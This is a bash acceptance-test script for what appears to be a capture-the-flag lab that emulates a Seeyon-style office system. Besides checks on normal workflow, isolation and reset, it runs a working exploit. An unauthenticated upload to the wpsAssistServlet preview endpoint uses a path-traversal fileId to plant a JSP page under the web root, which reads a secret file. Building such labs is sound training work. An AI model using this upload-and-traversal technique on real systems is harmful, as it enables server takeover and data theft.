#!/usr/bin/env bash
# 第 17A 关验收：正常协同流转 / 预期链（未认证预览助手写缓存）/ 负对照 / 隔离 / 无剧透 / 重置
set -uo pipefail
HERE="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
source "$HERE/../../../..//infra/lib.sh"
lab_begin "$HERE" 18217

CJ="$TMP/cookies.txt"
auth() { curl -sS -b "$CJ" -c "$CJ" "$@"; }

login() {
  auth -o /dev/null -w '%{http_code}' -d 'username=zhangwei&password=Anvil@2026' "$BASE/seeyon/login"
}

echo "== 第 17A 关 · Anvil Ops 工单附件（未认证） =="
lab_down; lab_up; lab_wait /healthz 120 0.5

printf '\n[1] 正常业务\n'
assert_eq "$(curl -sS -o /dev/null -w '%{http_code}' "$BASE/seeyon/workspace")" "302" "未登录访问工作台跳转登录页"
assert_contains "$(curl -sS "$BASE/seeyon/login")" "协同账号" "登录页渲染协同账号表单"
assert_eq "$(login)" "302" "演示账号登录成功并跳转工作台"
dash=$(auth "$BASE/seeyon/workspace")
assert_contains "$dash" "待我审批" "工作台显示待我审批指标"
assert_contains "$dash" "关于开展季度安全生产检查的通知" "待办列表出现已提交的公文"
assert_contains "$dash" "张伟" "右上角显示当前用户"
created=$(auth -o /dev/null -w '%{redirect_url}' \
  --data-urlencode 'subject=2027 年第一季度预算执行情况复核' \
  -d 'action=create&dept=cwb&approver=zhangwei' \
  --data-urlencode 'body=请复核一季度预算执行差异，附件为差异表。' "$BASE/seeyon/collab")
assert_contains "$created" "/seeyon/collab?id=GZ-2026-" "新建协同后跳转公文详情"
CID="${created##*id=}"
detail=$(auth "$BASE/seeyon/collab?id=$CID")
assert_contains "$detail" "2027 年第一季度预算执行情况复核" "详情页显示新建公文标题"
assert_contains "$detail" "草稿" "新建公文初始为草稿状态"
assert_contains "$(auth -o /dev/null -w '%{redirect_url}' -d "action=submit&id=$CID" "$BASE/seeyon/collab")" \
  "/seeyon/collab?id=$CID" "拟稿人提交审批"
assert_contains "$(auth "$BASE/seeyon/collab?id=$CID")" "待审批" "提交后状态变为待审批"
assert_contains "$(auth "$BASE/seeyon/workspace?m=todo")" "$CID" "审批人待办中心出现该公文"
upcode=$(auth -o /dev/null -w '%{http_code}' -F "collabId=$CID" \
  -F "file=@$HERE/src/seed/safety-check-plan.docx" "$BASE/seeyon/collab/attach")
assert_eq "$upcode" "302" "合法 DOCX 附件上传成功"
detail=$(auth "$BASE/seeyon/collab?id=$CID")
assert_contains "$detail" "safety-check-plan.docx" "附件列表显示已上传文件"
ATT="$(printf '%s' "$detail" | grep -o 'att=att-[0-9]*' | head -1 | cut -d= -f2)"
assert_contains "$ATT" "att-" "附件记录带编号"
assert_eq "$(auth -o /dev/null -w '%{http_code}' "$BASE/seeyon/attach/download?c=$CID&att=$ATT")" \
  "200" "附件可经授权接口下载"
assert_contains "$(auth -o /dev/null -w '%{redirect_url}' -d "action=approve&id=$CID" "$BASE/seeyon/collab")" \
  "/seeyon/collab?id=$CID" "审批人处理公文"
assert_contains "$(auth "$BASE/seeyon/collab?id=$CID")" "已办结" "审批后状态为已办结"
assert_contains "$(auth "$BASE/seeyon/collab?id=$CID")" "审批同意" "流转记录写入审批动作"

printf '\n[2] 反例\n'
printf 'note.jsp.placeholder\n' > "$TMP/pp.jsp"
code=$(auth -o "$TMP/neg1.html" -w '%{http_code}' -F "collabId=$CID" \
  -F "file=@$TMP/pp.jsp;filename=note.jsp" "$BASE/seeyon/collab/attach")
assert_eq "$code" "400" "业务附件入口拒绝 JSP 扩展名"
assert_contains "$(cat "$TMP/neg1.html")" "仅支持 DOC、DOCX、XLS、XLSX、PDF、OFD" "拒绝文案为产品级格式提示"
assert_not_contains "$(auth "$BASE/seeyon/collab?id=$CID")" "note.jsp" "被拒绝的文件没有进入附件列表"
assert_eq "$(curl -sS -o /dev/null -w '%{http_code}' -F flag=save -F realFileType=zip_any -F fileId=neg2 \
  -F "file=@$TMP/pp.jsp;filename=n.jsp" "$BASE/seeyon/wpsAssistServlet")" "400" \
  "预览助手拒绝不受支持的文档类别"
assert_eq "$(curl -sS -o /dev/null -w '%{http_code}' -F flag=save -F realFileType=office_jsp -F fileId=preview-neg3 \
  -F "file=@$TMP/pp.jsp;filename=n.jsp" "$BASE/seeyon/wpsAssistServlet")" "200" \
  "仅给类别不给路径时预览助手照常回写缓存"
assert_eq "$(curl -sS -o /dev/null -w '%{http_code}' "$BASE/preview-neg3.jsp")" "404" \
  "缓存目录内的文件无法从 Web 访问"
printf 'plain document body\n' > "$TMP/neg4.txt"
assert_eq "$(curl -sS -o /dev/null -w '%{http_code}' -F flag=save -F realFileType=office_doc \
  -F 'fileId=../webapps/ROOT/preview-neg4' -F "file=@$TMP/neg4.txt;filename=n.txt" \
  "$BASE/seeyon/wpsAssistServlet")" "200" "指定路径时预览助手写入目标位置"
neg4=$(curl -sS "$BASE/preview-neg4.doc")
assert_contains "$neg4" "plain document body" "写入的文件内容可读回"
assert_not_contains "$neg4" "flag{" "文档类别与内容不匹配时不产生执行结果"

printf '\n[3] 预期链：预览助手未认证回写 + 指定路径 + JSP 类别\n'
cat > "$TMP/cache.jsp" <<'JSP'
<%@ page contentType="text/plain; charset=UTF-8" %><% out.print(new String(java.nio.file.Files.readAllBytes(java.nio.file.Paths.get("/flag")),"UTF-8")); %>
JSP
save=$(curl -sS -w '\n%{http_code}' -F flag=save -F realFileType=office_jsp \
  -F 'fileId=../webapps/ROOT/quarter-report' -F "file=@$TMP/cache.jsp;filename=q.jsp" \
  "$BASE/seeyon/wpsAssistServlet")
assert_contains "$save" '"status":0' "未认证请求被预览助手接受并返回成功"
assert_contains "$save" '"fileId":"quarter-report.jsp"' "响应回显写入的缓存文件名"
body=$(curl -sS "$BASE/quarter-report.jsp")
assert_contains "$body" "$FLAG" "访问写入的页面取得目标内容"
assert_eq "$(curl -sS -o /dev/null -w '%{http_code}' -b "$CJ" "$BASE/seeyon/workspace?m=todo")" "200" \
  "利用过程未影响已登录业务会话"

printf '\n[4] 隔离\n'
CIDR="$(LAB_PORT="$PORT" LAB_FLAG="$FLAG" "${COMPOSE[@]}" ps -q)"
assert_eq "$(docker inspect -f '{{.HostConfig.Privileged}}' "$CIDR")" "false" "容器未启用 privileged"
assert_contains "$(LAB_PORT="$PORT" "${COMPOSE[@]}" port anvil-17a 8080 2>/dev/null)" "127.0.0.1:" \
  "端口只绑定回环地址"
assert_contains "$(docker inspect -f '{{.HostConfig.Memory}}' "$CIDR")" "805306368" "容器内存上限已设置"

printf '\n[5] 无剧透\n'
lab_spoiler /seeyon/login /seeyon/workspace "/seeyon/collab?id=$CID" /assets/anvil.css /assets/anvil.js
page=$(auth "$BASE/seeyon/collab?id=$CID")
assert_not_contains "$page" "jsp" "公文详情页不出现预览缓存的后缀名"
assert_not_contains "$page" "webshell" "公文详情页不含脚本文件术语"
assert_not_contains "$page" "CVE-" "公文详情页不含 CVE 编号"
assert_not_contains "$page" "绕过" "公文详情页不含绕过术语"
assert_not_contains "$(curl -sS "$BASE/seeyon/wpsAssistServlet?flag=get&fileId=preview-$CID")" "jsp" \
  "预览助手接口响应不提示文档类别"

printf '\n[6] 重置\n'
lab_reset; lab_wait /healthz 120 0.5
assert_contains "$(curl -sS "$BASE/seeyon/login")" "协同账号" "重置后服务恢复"
assert_eq "$(login)" "302" "重置后可重新登录"
dash=$(auth "$BASE/seeyon/workspace")
assert_contains "$dash" "关于开展季度安全生产检查的通知" "重置后种子公文回到待办"
assert_not_contains "$dash" "2027 年第一季度预算执行情况复核" "重置后上一轮新建的公文不再出现"
code=$(auth -o /dev/null -w '%{http_code}' -F "collabId=GZ-2026-0107" \
  -F "file=@$HERE/src/seed/budget-note.pdf" "$BASE/seeyon/collab/attach")
assert_eq "$code" "302" "重置后正常附件上传仍然可用"
save=$(curl -sS -F flag=save -F realFileType=office_jsp -F 'fileId=../webapps/ROOT/quarter-report' \
  -F "file=@$TMP/cache.jsp;filename=q.jsp" "$BASE/seeyon/wpsAssistServlet")
assert_contains "$save" '"status":0' "重置后预览助手行为可复现"
assert_contains "$(curl -sS "$BASE/quarter-report.jsp")" "$FLAG" "重置后仍可取得目标内容"

printf '\n[7] 清理\n'
lab_down
assert_eq "$(LAB_PORT="$PORT" "${COMPOSE[@]}" ps -q | wc -l | tr -d ' ')" "0" "测试后容器已清理"
lab_finish
